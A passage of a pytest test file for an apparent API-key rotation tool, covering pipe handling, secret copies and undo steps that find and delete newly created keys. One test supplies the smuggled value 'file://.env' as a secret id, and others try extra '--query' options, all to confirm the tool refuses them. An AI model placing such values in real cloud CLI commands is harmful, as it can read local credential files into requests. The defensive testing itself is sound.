    assert rotate_run._wait(_Running(5), object()) == 0
    monkeypatch.setattr(rotate_run, "_capacity", lambda stream: 16_384)
    assert rotate_run._wait(_Running(5), object()) is None


def test_a_linux_pipe_full_short_of_its_size_is_full(tmp_path, monkeypatch):
    # A short write leaves a page-sized slot part-used: 64,932 bytes fill a 65,536-byte pipe (Ubuntu 26.04).
    monkeypatch.setattr(rotate_run, "STUCK_SECONDS", 0.0)
    monkeypatch.setattr(rotate_run, "PAGE_BYTES", 4096)
    monkeypatch.setattr(rotate_run, "_waiting", lambda stream: 64_932)
    monkeypatch.setattr(fcntl, "F_GETPIPE_SZ", 1032, raising=False)
    monkeypatch.setattr(fcntl, "fcntl", lambda fd, what: 65_536)
    read, write = os.pipe()
    try:
        with os.fdopen(read, "rb") as stream:
            assert rotate_run._wait(_Running(5), stream) is None
    finally:
        os.close(write)


def test_a_pipe_its_program_makes_larger_is_measured_as_it_is_now(monkeypatch):
    # uutils' `head` (Ubuntu 26.04) makes its pipe larger as it writes: the size asked at the start is not its size.
    monkeypatch.setattr(rotate_run, "STUCK_SECONDS", 0.0)
    monkeypatch.setattr(rotate_run, "_waiting", lambda stream: 20_000)
    sizes = iter([16_384] + [1_048_576] * 10)
    monkeypatch.setattr(rotate_run, "_capacity", lambda stream: next(sizes))
    assert rotate_run._wait(_Running(5), object()) == 0


def test_a_pipe_s_capacity_is_asked_of_it_where_the_system_can_say(monkeypatch):

    read, write = os.pipe()
    try:
        with os.fdopen(read, "rb") as stream:
            monkeypatch.setattr(fcntl, "F_GETPIPE_SZ", 1032, raising=False)
            monkeypatch.setattr(fcntl, "fcntl", lambda fd, what: 65_536 if what == 1032 else 0)
            monkeypatch.setattr(rotate_run, "PAGE_BYTES", 4096)
            assert rotate_run._capacity(stream) == 65_536 - 4096
            monkeypatch.setattr(
                fcntl, "fcntl", lambda fd, what: (_ for _ in ()).throw(OSError("no"))
            )
            assert rotate_run._capacity(stream) == rotate_run.FULL_PIPE_BYTES
            monkeypatch.delattr(fcntl, "F_GETPIPE_SZ")
            assert rotate_run._capacity(stream) == rotate_run.FULL_PIPE_BYTES
    finally:
        os.close(write)


def test_a_copy_from_a_secret_that_prints_no_value_stops_before_anything_is_written(tmp_path):
    """What a binary secret's copy prints now (an empty line) is refused by the copy's own `grep .`."""

    written = tmp_path / "written"
    source, destination = stores.parse("aws-sm:prod/binary"), stores.parse("aws-sm:prod/copy")
    pipeline = stores.copy(source, destination)
    assert pipeline[0][-3:] == ("SecretString || ''", "--output", "text")
    filters = pipeline[1:-1]
    shell = " | ".join(
        " ".join(f"'{part}'" if " " in part or "\\" in part else part for part in command)
        for command in filters
    )
    done = subprocess.run(
        ["sh", "-c", f"set -o pipefail; printf '\\n' | {shell} > {written}"], capture_output=True
    )
    assert done.returncode != 0 and written.read_bytes() == b""


# --- How an undo finds what its step made ------------------------------------------------------------------

# The recipes whose undo finds the new key by the name the plan gave it; the others find it by a time or as "the other
# key", which could be another's.
BY_NAME = {"databricks-token": True, "pinecone-api-key": True, "openai-api-key": True, "azure-app-secret": True,
           "langsmith-api-key": True, "datadog-api-key": True, "aws-iam-key": False, "gcp-service-account-key": False}  # fmt: skip


def introduced(recipe: str, phase: str = "introduce") -> Plan:
    old, new = KEYS[recipe] if phase == "introduce" else ("", "")
    options = {
        "user": "ci", "old_key": old, "new_key": new, "app_id": "00000000-0000-0000-0000-000000000000", "years": 1,
        "lifetime_days": 90, "project": PROJECTS.get(recipe, "pppppppp-0000-0000-0000-000000000000"), "organization": "-Org_00000000000001",
        "name": NAMES.get(recipe, "PINECONE__PROD__PROJECT_EDITOR__V1"), "service_account": "svc_acct_0001",
        "store": ["databricks:ml/key"] if recipe == "databricks-token" else ["aws-sm:app/key"],
    } | MORE.get(recipe, {})  # fmt: skip
    return recipes.build(recipe, phase, options, {"VAULT_ADDR": "https://vault.example.com:8200"})


def listing(find: Step, *items: tuple[str, str]) -> str:
    """What a find's tool answers, listing these (name, id) items, in the form its step reads."""

    def nested(path: str, value: str) -> dict:
        # A dotted field is inside the item's objects (Datadog's `attributes.name`).
        first, _, rest = path.partition(".")
        return {first: nested(rest, value) if rest else value}

    if find.select:
        _, field, _, take = find.select
        rows = [nested(field, name) | nested(take, key) for name, key in items]
        return json.dumps({find.select[0]: rows} if find.select[0] else rows)
    return "\n".join(key for _, key in items)  # Azure: one id a line


@pytest.mark.parametrize("found", ["nothing", "one", "error"])
@pytest.mark.parametrize(("recipe", "by_name"), sorted(BY_NAME.items()))
def test_after_a_create_that_may_have_made_nothing_a_find_by_name_reports_and_deletes_nothing(recipe, by_name, found, monkeypatch):  # fmt: skip
    monkeypatch.setenv("OPENAI_ADMIN_KEY", "admin-key-for-the-stand-in")  # OpenAI's curl sends it
    monkeypatch.setenv("LANGSMITH_ADMIN_KEY", "admin-key-for-the-stand-in")  # and LangSmith's
    monkeypatch.setenv("DATADOG_ADMIN_API_KEY", "admin-key-for-the-stand-in")  # and Datadog's two
    monkeypatch.setenv("DATADOG_ADMIN_APP_KEY", "admin-key-for-the-stand-in")
    # A wait long enough to ask many times, were the find asked again.
    monkeypatch.setattr(rotate_run, "UNDO_WAIT_SECONDS", 0.5)
    monkeypatch.setattr(rotate_run, "UNDO_POLL_SECONDS", 0.0)
    built = introduced(recipe)
    create = next(step for step in built.steps if step.undo)
    find = create.undo[0]
    assert [inner.by_name for inner in create.undo if inner.effect == "read"] == [by_name]
    # Only AWS's find of the other key, which is not by name, may be asked again after a key surely made.
    assert [inner.retry for inner in create.undo if inner.effect == "read"] == [
        recipe == "aws-iam-key"
    ]
    # The plan says so, keeps saying so when read back, and shows it to the person who approves it.
    assert from_document(json.loads(json.dumps(built.document()))) == built
    assert (f"found by its name, {named(find)}:" in render(built)) == by_name
    key = KEYS[recipe][1]
    asked: list = []

    def answer(pipeline, secret):
        if pipeline == (("aws", "configure", "get", "cli_history"),):
            return False, "", "exit code 1"  # the aws tool keeps no history
        asked.append(pipeline)
        if secret:
            return False, "", f"{pipeline[0][0]} failed (exit code 1): {rotate_run.NOTHING_MADE}"
        if found == "error":
            return False, "", "the listing is unavailable"  # the find itself could not answer
        # Another run of the same plan, or this run's lost answer, made a key of the plan's name.
        return True, listing(find, *([(named(find), key)] if found == "one" else [])), ""

    results = execute(Plan(built.recipe, built.phase, built.inputs, (create,)), False, answer)
    undone = [result for result in results if "/undo/" in result.id]
    # Nothing is deleted, whatever is found: what is found may be another run's. Only the create and the find ran.
    if not by_name:
        assert undone == [] and len(asked) == 1
        # gcp's find needs the old key's time, which no step here gave: there is no command to show.
        assert f"{rotate_run.NOTHING_MADE}; nothing is undone" in results[0].detail
        assert ("look with" in results[0].detail) == (recipe != "gcp-service-account-key")
        return
    assert [result.id for result in undone] == [f"{create.id}/undo/{find.id}"] and len(asked) == 2
    if found == "nothing":
        # Nothing listed now, which may lag: ok, with the command to look again.
        again = shlex.join(fill(find.pipeline[0], {}))
        assert (undone[0].status, undone[0].detail) == (
            "ok",
            f"{rotate_run.NOTHING_TO_UNDO}; look again with {again} in a minute",
        )
    elif found == "one":
        delete = shlex.join(fill(create.undo[1].pipeline[0], {find.capture: key}))
        # A key that may be left: failed, so a scan of the log for failures sees it.
        assert (undone[0].status, undone[0].output) == ("failed", key)
        assert undone[0].detail == f"a key named {named(find)} exists (id {key}): if this run made it, delete it with {delete}"  # fmt: skip
    else:
        assert undone[0].status == "failed" and undone[0].detail.startswith(
            "the listing is unavailable; what was made may still be there: look with "
        )


@pytest.mark.parametrize(
    "failure",
    [
        f"tool gave no answer in 120 seconds: {rotate_run.MAYBE_MADE}",  # keylineage stopped it
        f"curl failed (exit code 28): {rotate_run.MAYBE_MADE}",  # sent, and no answer came
    ],
)
@pytest.mark.parametrize("by_name", [True, False])
def test_a_create_stopped_without_an_answer_is_treated_as_one_that_may_have_made_nothing(
    failure, by_name
):
    plan = named_plan(by_name)
    asked: list = []

    def answer(pipeline, secret):
        asked.append(pipeline[0][-1])
        return (
            (False, "", failure)
            if pipeline[0][-1] == "break"
            else (True, listing(plan.steps[0].undo[0], ("NAME", "k1")), "")
        )

    results = statuses(execute(plan, False, answer))
    if by_name:
        assert asked == ["break", "look"]
        assert results[1] == ("break/undo/look", "failed", "a key named NAME exists (id k1): if this run made it, delete it with tool k1 clean")  # fmt: skip
    else:
        assert asked == ["break"] and results == [
            ("break", "failed", f"{failure}; nothing is undone: look with tool look")
        ]


def named_plan(by_name: bool, *, delete: str = "<<found>>") -> Plan:
    """A step whose undo finds what it made, by the plan's name or not, then deletes it."""
    look = Step("look", "read look", "read", (("tool", "look"),), matches="[a-z0-9]+", capture="found", select=("data", "name", "NAME", "id"), by_name=by_name)  # fmt: skip
    return Plan(
        "r",
        "p",
        (("name", "NAME"),),
        (change("break", "NAME", undo=(look, change("clean", delete))),),
    )


@pytest.mark.parametrize("by_name", [True, False])
def test_after_a_value_surely_made_only_a_find_by_name_is_asked_again_and_then_deletes(
    by_name, monkeypatch
):
    # Stored nowhere, the value was made; a listing may not show it yet. A find by name is asked again until it does,
    # then deletes it. A find by time is asked once: asked again, it could find a value someone else made meanwhile.
    monkeypatch.setattr(rotate_run, "UNDO_WAIT_SECONDS", 3600.0)
    monkeypatch.setattr(rotate_run, "UNDO_POLL_SECONDS", 0.0)
    plan = named_plan(by_name)
    find = plan.steps[0].undo[0]
    asked: list[int] = []

    def answer(pipeline, secret):
        if pipeline[0][-1] == "break":
            return False, "", "store failed (exit code 2)"
        if pipeline[0][-1] == "look":
            asked.append(1)
            return True, listing(find, *([("NAME", "made")] if len(asked) == 3 else [])), ""
        return True, "", ""

    results = statuses(execute(plan, False, answer))
    if by_name:
        assert len(asked) == 3
        assert results[1:] == [("break/undo/look", "ok", ""), ("break/undo/clean", "ok", "")]
    else:
        assert len(asked) == 1
        assert results[1:] == [("break/undo/look", "failed", "the output is not of the expected form; what was made may still be there: look with tool look")]  # fmt: skip


def test_a_find_by_name_that_lists_nothing_after_a_value_surely_made_is_no_proof_none_was_made(
    monkeypatch,
):
    # The value was made (the store failed), and the listing has not shown it by the end of the wait: the undo fails,
    # and says the value may still be there. Nothing to undo is said only after a step that may have made nothing.
    monkeypatch.setattr(rotate_run, "UNDO_WAIT_SECONDS", 0.05)
    monkeypatch.setattr(rotate_run, "UNDO_POLL_SECONDS", 0.0)
    plan = named_plan(True)
    answers = {
        "break": (False, "", "store failed (exit code 2)"),
        "look": (True, listing(plan.steps[0].undo[0]), ""),
    }
    results = statuses(execute(plan, False, scripted(answers)))
    assert results[1:] == [("break/undo/look", "failed", "the output is not of the expected form; what was made may still be there: look with tool look")]  # fmt: skip


def test_a_found_key_whose_delete_cannot_be_filled_in_is_named_without_a_command():
    plan = named_plan(True, delete="<<never>>")
    answers = {"break": (False, "", f"tool failed (exit code 1): {rotate_run.NOTHING_MADE}"), "look": (True, listing(plan.steps[0].undo[0], ("NAME", "k1")), "")}  # fmt: skip
    assert statuses(execute(plan, False, scripted(answers)))[1] == ("break/undo/look", "failed", "a key named NAME exists (id k1)")  # fmt: skip


AZ_LIST = ("az", "ad", "app", "credential", "list")
# A find that keeps the one id it finds: each refusal below differs from it in one thing.
KEEPS = {"matches": "[a-z0-9]+", "capture": "found", "by_name": True}


@pytest.mark.parametrize(
    ("look", "inputs", "made"),
    [
        (Step("look", "read look", "read", (("tool", "look"),), **KEEPS), (("name", "NAME"),), "NAME"),  # no select: by time
        (Step("look", "read look", "read", (("tool", "look"),), select=("data", "created", "NAME", "id"), **KEEPS), (("name", "NAME"),), "NAME"),  # not a name field
        (Step("look", "read look", "read", (("tool", "look"),), select=("data", "name", "OTHER", "id"), **KEEPS), (("name", "NAME"),), "NAME"),  # not the plan's name
        (Step("look", "read look", "read", (("tool", "look"),), select=("data", "name", "NAME", "id"), **KEEPS), (("project", "NAME"),), "NAME"),  # not a name input
        # The plan's name, and the find's, are another's: the step makes OWN. An input and a select edited together.
        (Step("look", "read look", "read", (("tool", "look"),), select=("data", "name", "NAME", "id"), **KEEPS), (("name", "NAME"),), "OWN"),  # another's name
        (Step("look", "read look", "read", (("tool", "look"),), select=("data", "name", "NAME", "id"), matches="[a-z0-9]+", by_name=True), (("name", "NAME"),), "NAME"),  # keeps nothing
        (Step("look", "read look", "read", (("tool", "look"),), select=("data", "name", "NAME", "id"), matches="[a-z0-9]*", capture="found", by_name=True), (("name", "NAME"),), "NAME"),  # takes "" for an id
        (Step("look", "read look", "read", ((*AZ_LIST, "--query", "[?displayName=='NAME'].keyId | [0]"),), **KEEPS), (("display_name", "NAME"),), "NAME"),  # takes the first of two
        (Step("look", "read look", "read", ((*AZ_LIST, "--query", "[?displayName=='NAME'].keyId"),), capture="found", by_name=True), (("display_name", "NAME"),), "NAME"),  # no pattern to fail two
        # az takes the last of two `--query`s: "the first secret of any name".
        (Step("look", "read look", "read", ((*AZ_LIST, "--query", "[?displayName=='NAME'].keyId", "--query", "[0].keyId"),), **KEEPS), (("display_name", "NAME"),), "NAME"),  # two queries
    ],
)  # fmt: skip
def test_by_name_is_refused_on_a_find_that_is_not_by_the_plan_s_own_name(look, inputs, made):
    with pytest.raises(PlanError, match="finds by name only by the name this plan gives its step"):
        Plan("r", "p", inputs, (change("break", made, undo=(look,)),))


@pytest.mark.parametrize(
    ("argument", "gives"),
    [
        ("NAME", True),  # the argument itself: databricks' comment, pc's --name, az's --display-name
        ("--name=NAME", True),
        ('{"name":"NAME","scopes":["x"]}', True),  # a JSON body's value: OpenAI's
        ("https://api.example.com/v1/NAME", False),  # a part of a URL
        ("SOMEONE_NAME__V2", False),  # a part of another value
        ('{"name":"SOMEONE_NAME"}', False),
        ('["NAME"]', False),  # JSON, but no body of fields
        ('{"name":{"inner":"NAME"}}', False),  # not a value of the body itself
        # Inside the body's objects, only at the find's own field: this find picks by `name`, not by a dotted path.
        ('{"data":{"attributes":{"name":"NAME"}}}', False),
    ],
)  # fmt: skip
def test_a_find_by_name_is_by_a_name_its_step_gives_whole(argument, gives):
    look = Step(
        "look",
        "read look",
        "read",
        (("tool", "look"),),
        select=("data", "name", "NAME", "id"),
        **KEEPS,
    )
    make = Step("break", "change break", "delete", (("tool", argument),), undo=(look,))
    if gives:
        assert Plan("r", "p", (("name", "NAME"),), (make,)).steps[0].undo[0].by_name
    else:
        with pytest.raises(
            PlanError, match="finds by name only by the name this plan gives its step"
        ):
            Plan("r", "p", (("name", "NAME"),), (make,))


@pytest.mark.parametrize(
    ("argument", "gives"),
    [
        ('{"data":{"type":"api_keys","attributes":{"name":"NAME","remote_config_read_enabled":true}}}', True),  # Datadog's
        ('{"data":{"attributes":{"name":"NAME"}}}', True),
        # Only under `data`, where Datadog reads it (the security review of #22): not at the top, nor beside `data`.
        ('{"attributes":{"name":"NAME"}}', False),
        ('{"name":"NAME"}', False),
        ('{"data":{"attributes":{"name":"OTHER"}},"x":{"attributes":{"name":"NAME"}}}', False),
        ('{"data":{"attributes":{"name":"OTHER"}},"name":"NAME"}', False),
        ('{"data":{"attributes":{"label":"NAME"}}}', False),  # another field
        ('{"data":{"name":"NAME"}}', False),  # not where the find reads it back
        ('{"data":{"attributes":{"name":{"inner":"NAME"}}}}', False),
        ('{"data":{"attributes":{"name":"SOMEONE_NAME"}}}', False),
    ],
)  # fmt: skip
def test_a_find_by_a_field_inside_objects_is_by_a_name_its_step_gives_at_that_field(
    argument, gives
):
    listing = http.request("datadog-us1", "GET", "/api/v2/api_keys?page%5Bsize%5D=100&sort=name")
    look = Step("look", "read look", "read", (listing,), select=("data", "attributes.name", "NAME", "id"), **KEEPS)  # fmt: skip
    make = Step("break", "change break", "delete", (("tool", argument),), undo=(look,))
    if gives:
        assert Plan("r", "p", (("name", "NAME"),), (make,)).steps[0].undo[0].by_name
    else:
        with pytest.raises(
            PlanError, match="finds by name only by the name this plan gives its step"
        ):
            Plan("r", "p", (("name", "NAME"),), (make,))


@pytest.mark.parametrize("name", ["api_keys", "V2", "keylineage", "PROD"])
def test_a_find_by_name_is_refused_for_a_part_of_what_the_create_sends(name):
    # The review of #17: OpenAI's create step holds `api_keys` in its URL, and a name holds `V2`. A plan whose name input
    # and find were both edited to such a part names no key its step makes.
    for recipe in [r for r, by_name in BY_NAME.items() if by_name]:
        plan = introduced(recipe)
        create = next(step for step in plan.steps if step.undo)
        find = replace(
            create.undo[0],
            select=create.undo[0].select
            and (*create.undo[0].select[:2], name, create.undo[0].select[3]),
        )
        if not find.select:  # Azure: by its --query
            find = replace(find, pipeline=(tuple(f"[?displayName=='{name}'].keyId" if w.startswith("[?") else w for w in find.pipeline[0]),))  # fmt: skip
        inputs = tuple(
            (k, name if k in ("name", "comment", "display_name") else v) for k, v in plan.inputs
        )
        with pytest.raises(
            PlanError, match="finds by name only by the name this plan gives its step"
        ):
            Plan(plan.recipe, plan.phase, inputs, (replace(create, undo=(find, *create.undo[1:])),))


def test_the_five_plans_that_find_by_name_give_the_name_whole():
    plans = [introduced(r) for r, by_name in BY_NAME.items() if by_name] + [
        introduced("pinecone-api-key", "create")
    ]
    for plan in plans:
        create = next(step for step in plan.steps if step.undo)
        assert create.undo[0].by_name and from_document(plan.document()) == plan


@pytest.mark.parametrize(
    "extra",
    [
        ("--query=[0].keyId",),
        ("--quer", "[0].keyId"),
        ("--q", "[0].keyId"),
        ("--query", "[0].keyId"),
    ],
)
def test_a_find_gives_one_query_and_nothing_az_or_aws_takes_for_another(extra):
    # az and aws take the last query given, an `=` form and an abbreviation among them (the review of #17, run with aws).
    azure = Step(
        "look",
        "read look",
        "read",
        ((*AZ_LIST, "--query", "[?displayName=='NAME'].keyId", *extra),),
        **KEEPS,
    )
    assert (
        named(replace(azure, pipeline=((*AZ_LIST, "--query", "[?displayName=='NAME'].keyId"),)))
        == "NAME"
    )
    assert named(azure) == ""
    aws = aws_find()
    assert other_key(aws) == "AKIAOLD1234567890123"
    assert other_key(replace(aws, pipeline=((*aws.pipeline[0], *extra),))) == ""
    with pytest.raises(PlanError, match="is asked again only as the find of a user's other key"):
        Plan("r", "p", (("old_key", "AKIAOLD1234567890123"),), (change("break", undo=(replace(aws, pipeline=((*aws.pipeline[0], *extra),)),)),))  # fmt: skip


def test_only_an_undo_s_read_finds_by_name_and_a_plan_without_it_keeps_its_hash():
    with pytest.raises(PlanError, match="only a read step finds by name"):
        change("clean", by_name=True)
    with pytest.raises(PlanError, match="only an undo's find finds by name"):
        Plan("r", "p", (("name", "NAME"),), (named_plan(True).steps[0].undo[0],))
    plain, by_name = named_plan(False), named_plan(True)
    # Not written when false: a plan made before the field keeps its hash.
    assert "by_name" not in json.dumps(plain.document())
    assert (
        by_name.document()["steps"][0]["undo"][0]["by_name"] is True and by_name.hash != plain.hash
    )
    az_find = Step("look", "read look", "read", ((*AZ_LIST, "--query", "[?displayName=='N1'].keyId"),), **KEEPS)  # fmt: skip
    # The step gives the name as an option's value (`--display-name=N1`): whole, after the `=`.
    assert named(az_find) == "N1" and Plan(
        "r",
        "p",
        (("display_name", "N1"),),
        (change("break", "--display-name=N1", undo=(az_find,)),),
    )
    # A plan with a find by name is 1.1, so a build that reads only 1.0 refuses it by its schema; others stay 1.0.
    assert (plain.document()["schema"], by_name.document()["schema"]) == ("1.0", "1.1")
    # aws-iam-key's find is asked again (`retry`): 1.1 too. So is a plan that writes a Secrets Manager secret, whose
    # version is read before and after the write (`differs`): all of these write `aws-sm:app/key`.
    for recipe in BY_NAME:
        plan = introduced(recipe)
        assert from_document(plan.document()) == plan
        assert plan.schema == "1.1"
    for plan, other in ((by_name, "1.0"), (plain, "1.1")):
        claimed = plan.document() | {"schema": other}
        with pytest.raises(
            PlanError,
            match=f"the plan has schema {re.escape(other)}, but its steps are those of schema",
        ):
            from_document(claimed)
    doctored = by_name.document()
    doctored["steps"][0]["undo"][0]["by_name"] = "yes"
    with pytest.raises(PlanError, match="a step's fields are not as keylineage writes them"):
        from_document(doctored)


def aws_find(old: str = "AKIAOLD1234567890123", **fields) -> Step:
    query = f"AccessKeyMetadata[?AccessKeyId!='{old}'].AccessKeyId | [0]"
    return Step("look", "read look", "read", (("aws", "iam", "list-access-keys", "--user-name", "ci", "--query", query, "--output", "text"),), **({"matches": "[A-Z0-9]+", "capture": "found", "retry": True} | fields))  # fmt: skip


def test_aws_s_find_of_the_other_key_is_asked_again_once_the_key_is_surely_made(monkeypatch):
    # IAM allows two keys, and the plan checked the user had only the old one: once this run's key is made, the other key
    # is it, so the find may be asked again while IAM's list lags. After a create that may have made nothing, it is not.
    monkeypatch.setattr(rotate_run, "UNDO_WAIT_SECONDS", 3600.0)
    monkeypatch.setattr(rotate_run, "UNDO_POLL_SECONDS", 0.0)
    built = introduced("aws-iam-key")
    create = next(step for step in built.steps if step.undo)
    find = create.undo[0]
    assert find.retry and not find.by_name and other_key(find) == KEYS["aws-iam-key"][0]
    assert f"the user's key other than {KEYS['aws-iam-key'][0]}: asked again" in render(built)
    assert from_document(json.loads(json.dumps(built.document()))) == built
    new = KEYS["aws-iam-key"][1]
    for failure, asks in (("aws secretsmanager failed (exit code 254)", 3), (f"aws iam failed (exit code 254): {rotate_run.NOTHING_MADE}", 0)):  # fmt: skip
        asked: list = []

        def answer(pipeline, secret, failure=failure, asked=asked):
            if secret:
                return False, "", failure
            if pipeline[0][2] == "list-access-keys":
                asked.append(1)
                return True, new if len(asked) == 3 else "None", ""
            return True, "", ""

        results = statuses(
            execute(Plan(built.recipe, built.phase, built.inputs, (create,)), False, answer)
        )
        assert len(asked) == asks
        if asks:
            assert results[1:] == [("create-and-store/undo/find-the-new-key", "ok", ""), ("create-and-store/undo/delete-the-new-key", "ok", "")]  # fmt: skip
        else:
            assert "nothing is undone: look with aws iam list-access-keys" in results[0][2]


@pytest.mark.parametrize(
    ("undo", "inputs"),
    [
        ((aws_find(old="AKIAOTHER123456789012"),), (("old_key", "AKIAOLD1234567890123"),)),  # leaves out another key
        ((aws_find(),), ()),  # no old key in the plan
        ((aws_find(matches=""),), (("old_key", "AKIAOLD1234567890123"),)),  # no pattern to fail on other output
        ((aws_find(matches="[A-Z0-9]*"),), (("old_key", "AKIAOLD1234567890123"),)),  # takes "" for an id
        ((aws_find(capture=""),), (("old_key", "AKIAOLD1234567890123"),)),  # keeps nothing
        # The aws CLI takes the last of two `--query`s: any key of the user.
        ((replace(aws_find(), pipeline=((*aws_find().pipeline[0], "--query", "AccessKeyMetadata[0].AccessKeyId"),)),), (("old_key", "AKIAOLD1234567890123"),)),  # two queries
        ((Step("look", "read look", "read", (("tool", "look"),), retry=True),), (("old_key", "AKIAOLD1234567890123"),)),  # not that find
        ((replace(named_plan(True).steps[0].undo[0], retry=True),), (("name", "NAME"), ("old_key", "AKIAOLD1234567890123"))),  # a find by name is not that find
    ],
)  # fmt: skip
def test_retry_is_refused_on_any_find_but_aws_s_other_key_of_the_plan_s_old_one(undo, inputs):
    with pytest.raises(PlanError, match="is asked again only as the find of a user's other key"):
        Plan("r", "p", inputs, (change("break", "NAME", undo=undo),))


def test_retry_is_only_an_undo_s_read_written_when_set_and_read_back_as_a_bool():
    with pytest.raises(PlanError, match="only a read step is asked again"):
        change("clean", retry=True)
    with pytest.raises(PlanError, match="only an undo's find finds by name or is asked again"):
        Plan("r", "p", (("old_key", "AKIAOLD1234567890123"),), (aws_find(),))
    plan = Plan(
        "r", "p", (("old_key", "AKIAOLD1234567890123"),), (change("break", undo=(aws_find(),)),)
    )
    assert plan.document()["steps"][0]["undo"][0]["retry"] is True
    assert plan.schema == plan.document()["schema"] == "1.1"
    unretried = Plan("r", "p", (), (change("break", undo=(aws_find(retry=False),)),))
    assert "retry" not in json.dumps(unretried.document())
    assert unretried.schema == "1.0"
    doctored = plan.document()
    doctored["steps"][0]["undo"][0]["retry"] = 1
    with pytest.raises(PlanError, match="a step's fields are not as keylineage writes them"):
        from_document(doctored)


@pytest.mark.parametrize(
    ("recipe", "status"),
    [
        # Databricks leaves an empty token list out: `{}` is no token, so there is nothing to undo.
        ("databricks-token", "ok"),
        # OpenAI always sends its list: `{}` is no listing, so the find fails and says where to look.
        ("openai-api-key", "failed"),
        # LangSmith's listing is a bare array: an object, `{}` included, is no listing.
        ("langsmith-api-key", "failed"),
        # Datadog always sends its `data`, an empty list when there is no key.
        ("datadog-api-key", "failed"),
    ],
)
def test_an_empty_object_after_a_create_that_may_have_made_its_key_is_nothing_only_where_the_listing_leaves_it_out(recipe, status, monkeypatch):  # fmt: skip
    monkeypatch.setenv("OPENAI_ADMIN_KEY", "admin-key-for-the-stand-in")
    monkeypatch.setenv("LANGSMITH_ADMIN_KEY", "admin-key-for-the-stand-in")
    monkeypatch.setenv("DATADOG_ADMIN_API_KEY", "admin-key-for-the-stand-in")
    monkeypatch.setenv("DATADOG_ADMIN_APP_KEY", "admin-key-for-the-stand-in")
    built = introduced(recipe)
    create = next(step for step in built.steps if step.undo)
    answers = iter(
        [(False, "", f"{recipe} failed (exit code 1): {rotate_run.NOTHING_MADE}"), (True, "{}", "")]
    )

    def answer(pipeline, secret):
        # The aws tool, asked whether it keeps a history, has no such setting.
        return (False, "", "exit code 1") if "cli_history" in pipeline[0] else next(answers)

    results = execute(Plan(built.recipe, built.phase, built.inputs, (create,)), False, answer)
    undone = [result for result in results if "/undo/" in result.id]
    assert [result.status for result in undone] == [status]
    assert undone[0].detail.startswith(rotate_run.NOTHING_TO_UNDO) == (status == "ok")
    if status == "failed":
        assert undone[0].detail.startswith("the output holds no list to choose from; what was made may still be there: look with ")  # fmt: skip


@pytest.mark.parametrize("path", ["fill", "read"])
@pytest.mark.parametrize("recipe", ["openai-api-key", "aws-iam-key"])
def test_a_step_refused_before_its_first_program_made_nothing_and_no_undo_step_runs(recipe, path, monkeypatch):  # fmt: skip
    # The review of PR #15: a create refused before it ran (a value not filled in, or a filled read not as keylineage
    # writes it) was taken to have made its key, and its undo deleted a key of the plan's name: another run's.
    monkeypatch.setenv("OPENAI_ADMIN_KEY", "admin-key-for-the-stand-in")
    built = introduced(recipe)
    create = next(step for step in built.steps if step.undo)
    take = Step("take", "Take a value", "read", (("pc", "api-key", "list", "--id", "p", "--json"),), select=("", "id", "x", "name"), capture="x")  # fmt: skip
    if path == "fill":  # a change given a value that is no plain id
        refused = replace(create, pipeline=((*create.pipeline[0], "<<x>>"), *create.pipeline[1:]))
        taken = "a/b"
    else:  # a read given a value its own shape refuses
        # A find by name is accepted only under a step that gives the name whole (the review of #17): this read names it,
        # in a shape keylineage does not write, so it is refused whatever it is given.
        gives = ("--name", named(create.undo[0])) if create.undo[0].by_name else ()
        refused = Step("read-it", "Read", "read", (("aws", "secretsmanager", "describe-secret", "--secret-id", "<<x>>", *gives),), undo=create.undo)  # fmt: skip
        taken = "file://.env"
        # A plan holding such a step is not read back (the security review of PR #27): only a step that carries a value
        # has an undo. Run as built here, nothing of its undo runs all the same.
        with pytest.raises(PlanError, match="step read-it has an undo, but carries no secret"):
            from_document(Plan(built.recipe, built.phase, built.inputs, (take, refused)).document())
    find = refused.undo[0]
    asked: list = []

    def answer(pipeline, secret):
        asked.append(pipeline[0])
        if pipeline[0][0] == "pc":
            return True, json.dumps([{"id": "x", "name": taken}]), ""
        return True, listing(find, *([(named(find), KEYS[recipe][1])] if find.by_name else [])), ""

    results = execute(Plan(built.recipe, built.phase, built.inputs, (take, refused)), False, answer)
    assert results[1].status == "failed" and results[1].detail.endswith(
        f"; {rotate_run.NOTHING_RUN}"
    )
    assert results[1].nothing_ran
    # Nothing ran, so nothing was made: no undo step runs, not even a find by name, which could only find another
    # run's key (the reviews of PRs #13 and #17).
    assert len(results) == 2 and find.pipeline[0] not in asked and asked[-1] == take.pipeline[0]


@pytest.mark.parametrize(
    ("said", "found"),
    [
        # The program that makes the key could not be started: nothing ran, so no undo step runs, not even the find.
        (rotate_run.NothingRan("curl could not be run: No such file or directory"), False),
        # It ran and failed, or had no full answer: it may have made the key, so a find by name still looks.
        (f"curl failed (exit code 22): {rotate_run.NOTHING_MADE}", True),
        (f"curl failed (exit code 28): {rotate_run.MAYBE_MADE}", True),
        # It ran, though its detail holds the words that say nothing did (a vendor's `fails`, a tool's complaint): it is
        # the flag that says nothing ran, never the text, so the find still looks (the contract review of PR #27).
        (f"curl failed (exit code 22): {rotate_run.NOTHING_MADE}; {rotate_run.NOTHING_RUN}", True),
    ],
)
@pytest.mark.parametrize("recipe", ["openai-api-key", "aws-iam-key"])
def test_a_find_runs_only_when_the_program_that_makes_the_key_may_have_made_it(recipe, said, found, monkeypatch):  # fmt: skip
    monkeypatch.setenv("OPENAI_ADMIN_KEY", "admin-key-for-the-stand-in")
    built = introduced(recipe)
    create = next(step for step in built.steps if step.undo)
    find = create.undo[0]
    asked: list = []

    def answer(pipeline, secret):
        asked.append(pipeline[0])
        if secret:
            return False, "", said
        return True, listing(find, (named(find), KEYS[recipe][1])) if find.by_name else "", ""

    results = execute(Plan(built.recipe, built.phase, built.inputs, (create,)), False, answer)
    undone = [result for result in results if "/undo/" in result.id]
    # A find by name looks only when the key may have been made; a find of any other kind never runs when unsure.
    assert len(undone) == (1 if found and find.by_name else 0) and asked.count(
        find.pipeline[0]
    ) == len(undone)
    assert not any("delete" in " ".join(command) or "DELETE" in command for command in asked)
    assert results[0].nothing_ran == (not found)
    if not found:
        assert results[0].detail == f"{said}: {rotate_run.NOTHING_RUN}"


def test_a_step_none_of_which_ran_is_judged_before_anything_else_its_detail_says(monkeypatch):
    # The security review of PR #27: what `execute` does after a step none of which ran comes first, ahead of what
    # follows from the rest of its detail (`MAYBE_STORED`, and what a merge may add): it made nothing, so nothing of it
    # is undone, and nothing says to write the store again.
    monkeypatch.setenv("OPENAI_ADMIN_KEY", "admin-key-for-the-stand-in")
    built = introduced("openai-api-key")
    create = next(step for step in built.steps if step.undo)
    asked: list = []

